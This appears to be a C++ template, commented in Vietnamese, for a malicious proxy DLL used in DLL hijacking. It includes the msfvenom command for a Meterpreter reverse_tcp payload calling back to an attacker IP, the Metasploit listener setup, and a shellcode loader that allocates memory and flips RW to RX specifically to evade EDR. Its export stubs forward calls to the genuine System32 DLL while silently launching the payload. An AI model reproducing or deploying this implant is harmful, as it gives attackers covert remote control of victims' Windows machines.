#include <windows.h>
#include <cstdio>
#include <cstring>
// TODO: Thêm header nếu cần cho exported functions
// #include <propsys.h>
// #pragma comment(lib, "xxx.lib")

// ============================================================
// METERPRETER PAYLOAD
// ============================================================
// Sinh shellcode bằng msfvenom:
//
//   msfvenom -p windows/x64/meterpreter/reverse_tcp \
//       LHOST=<attacker_ip> LPORT=4444 \
//       -f c -o shellcode.c
//
// Bên Kali/attacker, mở listener:
//
//   msfconsole
//   use exploit/multi/handler
//   set payload windows/x64/meterpreter/reverse_tcp
//   set LHOST <attacker_ip>
//   set LPORT 4444
//   exploit
//
// ============================================================

// TODO: Paste shellcode từ msfvenom vào đây
unsigned char shellcode[] =
    "\xfc\x48\x83\xe4\xf0..."   // ← THAY BẰNG SHELLCODE THỰC TẾ
    "\x00\x00\x00";

SIZE_T shellcodeSize = sizeof(shellcode);

static BOOL g_bPayloadExecuted = FALSE;

// ============================================================
// PAYLOAD EXECUTION — Inject shellcode vào memory và chạy
// ============================================================
DWORD WINAPI PayloadThread(LPVOID lpParam) {

    PVOID pExecMem      = NULL;
    DWORD dwOldProtect  = 0;

    // Bước 1: Cấp phát vùng nhớ RW
    pExecMem = VirtualAlloc(NULL, shellcodeSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pExecMem) return 1;

    // Bước 2: Copy shellcode vào vùng nhớ
    memcpy(pExecMem, shellcode, shellcodeSize);

    // Bước 3: Đổi permission RW → RX (tránh RWX bị EDR detect)
    if (!VirtualProtect(pExecMem, shellcodeSize,
        PAGE_EXECUTE_READ, &dwOldProtect)) {
        VirtualFree(pExecMem, 0, MEM_RELEASE);
        return 1;
    }

    // Bước 4: Chạy shellcode — cast thành function pointer rồi gọi
    auto execShellcode = reinterpret_cast<void(*)()>(pExecMem);
    execShellcode();

    // Cleanup (thường không tới đây vì Meterpreter chiếm thread)
    VirtualFree(pExecMem, 0, MEM_RELEASE);
    return 0;
}

void RunPayload() {
    if (!g_bPayloadExecuted) {
        g_bPayloadExecuted = TRUE;
        HANDLE hThread = CreateThread(nullptr, 0, PayloadThread, nullptr, 0, nullptr);
        if (hThread) CloseHandle(hThread);
    }
}

// ============================================================
// HELPER: Load DLL gốc từ System32
// ============================================================
HMODULE GetLegitDll() {
    static HMODULE hLegit = nullptr;
    if (!hLegit) {
        CHAR szPath[MAX_PATH]{};
        GetSystemDirectoryA(szPath, MAX_PATH);
        // TODO: Thay tên DLL gốc
        strcat_s(szPath, MAX_PATH, "\\TODO_dll_name.dll");
        hLegit = LoadLibraryA(szPath);
    }
    return hLegit;
}

// ============================================================
// EXPORTED FUNCTIONS — Proxy tới DLL gốc
// ============================================================
// extern "C" = BẮT BUỘC trong C++
//   → Tắt name mangling
//   → Tên export giữ nguyên (app GetProcAddress đúng tên)
//
// Không có extern "C":
//   Export: ?FuncName@@YAJAEBU_GUID@@PEAPEAX@Z   ← SAI
// Có extern "C":
//   Export: FuncName                               ← ĐÚNG
//
// TODO: Điền function signature tìm được từ xdbg
// Copy block dưới đây cho MỖI hàm export cần proxy:
// ============================================================

/*
using fn_FuncName = RETURN_TYPE (CALLING_CONV*)(PARAM1, PARAM2, ...);

extern "C" __declspec(dllexport)
RETURN_TYPE CALLING_CONV FuncName(PARAM1 p1, PARAM2 p2, ...) {

    RunPayload();   // Chạy Meterpreter lần đầu

    HMODULE hLegit = GetLegitDll();
    if (!hLegit) return ERROR_VALUE;

    auto pOriginal = reinterpret_cast<fn_FuncName>(
        GetProcAddress(hLegit, "FuncName"));
    if (!pOriginal) return ERROR_VALUE;

    return pOriginal(p1, p2, ...);
}
*/

// ============================================================
// DLLMAIN
// ============================================================
BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason) {
        case DLL_PROCESS_ATTACH:
            DisableThreadLibraryCalls(hModule);

            // Template B hoặc C: Uncomment dòng dưới
            // Template A: KHÔNG uncomment (payload chạy trong hàm export)
            // RunPayload();

            break;
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}